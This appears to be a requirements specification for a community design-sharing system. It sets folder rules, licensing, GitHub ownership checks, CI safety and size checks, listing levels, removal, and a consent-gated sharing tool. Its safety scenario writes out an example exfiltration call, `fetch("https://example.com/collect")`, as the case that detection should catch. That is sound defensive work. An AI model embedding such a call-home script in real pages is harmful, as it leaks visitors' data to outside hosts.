## ADDED Requirements

### Requirement: Community Folder
Community designs SHALL live in `community/designs/<slug>/` with `design.json`, `index.html`, `IMAGES.md` when the design has pictures, and an optional `assets/` folder. Each creator SHALL have one record at `community/creators/<github-id>.json`, where the id is the number of their GitHub account. The folder SHALL NOT be part of any published npm package or the VS Code extension.

#### Scenario: Creator renames their GitHub account
- **WHEN** a creator changes their GitHub username
- **THEN** their record and designs SHALL stay linked to them without a change to either

#### Scenario: Package contents
- **WHEN** a release is packed
- **THEN** no file under `community/` SHALL be in it, other than the generated index in the content package

### Requirement: Design Record
`design.json` SHALL give the title, description, kind, tags, `creatorId`, licence, a brief of at most 500 characters and the date submitted. It SHALL NOT hold instructions for an agent, and the design's folder SHALL NOT contain a `SKILL.md`. CI SHALL fail a record that is missing a field, names a creator with no record, or has an unknown field.

#### Scenario: Unknown field
- **WHEN** a submission's `design.json` has a `level` field
- **THEN** CI SHALL fail and say that levels are set by maintainers

### Requirement: Licence
A new community design SHALL be licensed CC BY 4.0. A design moved from awesome-open-design MAY keep its original licence. The pull request template's community section SHALL ask the contributor to confirm that they made the design, may license it, and understand that others may use it commercially with credit.

#### Scenario: Other licence on a new design
- **WHEN** a new submission sets its licence to `CC-BY-NC-4.0`
- **THEN** CI SHALL fail and say the licence must be CC BY 4.0

### Requirement: Ownership Check
CI SHALL fail a pull request that adds or changes a community design or creator record whose GitHub id is not the pull request author's, unless a maintainer has added the `creator-confirmed` label. A change made by a repository maintainer SHALL be reported rather than failed.

#### Scenario: Own design
- **WHEN** the pull request author's GitHub id equals the design's `creatorId`
- **THEN** the ownership check SHALL pass

#### Scenario: Someone else's design
- **WHEN** a contributor submits a design under another person's id without the label
- **THEN** CI SHALL fail and explain how that person can confirm

#### Scenario: Changing another creator's design
- **WHEN** a pull request edits a design that another creator owns, even if it also changes `creatorId` to its author
- **THEN** CI SHALL fail

### Requirement: Safety Check
CI SHALL fail a community design that loads a file from another host (other than Google Fonts stylesheets and fonts), makes a network call, evaluates code from text, hides encoded scripts, or submits a form elsewhere. It SHALL fail a design with a picture that `IMAGES.md` doesn't list with its source and licence, or its model, prompt and date. Each failure SHALL name the file and line. The check SHALL run without repository secrets.

#### Scenario: Page that calls home
- **WHEN** a design's script calls `fetch("https://example.com/collect")`
- **THEN** CI SHALL fail and name the file and line

#### Scenario: Unlisted picture
- **WHEN** `assets/hero.webp` isn't in `IMAGES.md`
- **THEN** CI SHALL fail and name the picture

### Requirement: Size Limits
A community design SHALL have at most 400 KB of pictures and at most 1 MB of files in all.

#### Scenario: Heavy photo
- **WHEN** a design's pictures total 900 KB
- **THEN** CI SHALL fail with the total and the limit

### Requirement: Levels
A community design SHALL be `featured`, `listed` or `link-only`. `community/levels.json` SHALL set levels and be owned by the maintainers. A design it doesn't name SHALL be `listed` when the kit's check reports no errors, and `link-only` otherwise. A link-only design SHALL have a page and be remixable by id but SHALL NOT appear in any listing. A featured design SHALL have no check errors and a `ship` verdict from the design critic.

#### Scenario: Design with a check error
- **WHEN** a merged design passes the safety check but the design check reports an overflow error
- **THEN** it SHALL be link-only, and its pull request SHALL say what would get it listed

#### Scenario: Featured with an error
- **WHEN** `levels.json` features a design that has a check error
- **THEN** CI SHALL fail and name it

### Requirement: Removal
A creator SHALL be able to have a design removed by a pull request or an issue, without giving a reason. A maintainer SHALL be able to mark a design `removed` in `levels.json` at once. A removed design SHALL be gone from the site, the index and remixing with the next site build. The creators guide SHALL say that copies already made keep their licence and that git history keeps the files.

#### Scenario: Rights complaint
- **WHEN** a maintainer marks a design `removed` and the site is built
- **THEN** its page SHALL be gone, and an installed kit with a refreshed index SHALL no longer list or fetch it

### Requirement: Sharing from the Kit
`share_feima_design_artifact_to_community` SHALL prepare a submission in the community folder's format from the user's artifact, including the creator record when it is their first. It SHALL run the community checks locally before publishing. It SHALL show the user what will be public (the design, their GitHub name, the licence) and open a pull request into `dev` only after the user agrees.

#### Scenario: First submission
- **WHEN** a user shares their first design and agrees to publish
- **THEN** the pull request SHALL hold one design folder and one creator record, and nothing else

#### Scenario: User declines
- **WHEN** the user doesn't agree to publish
- **THEN** nothing SHALL leave their computer
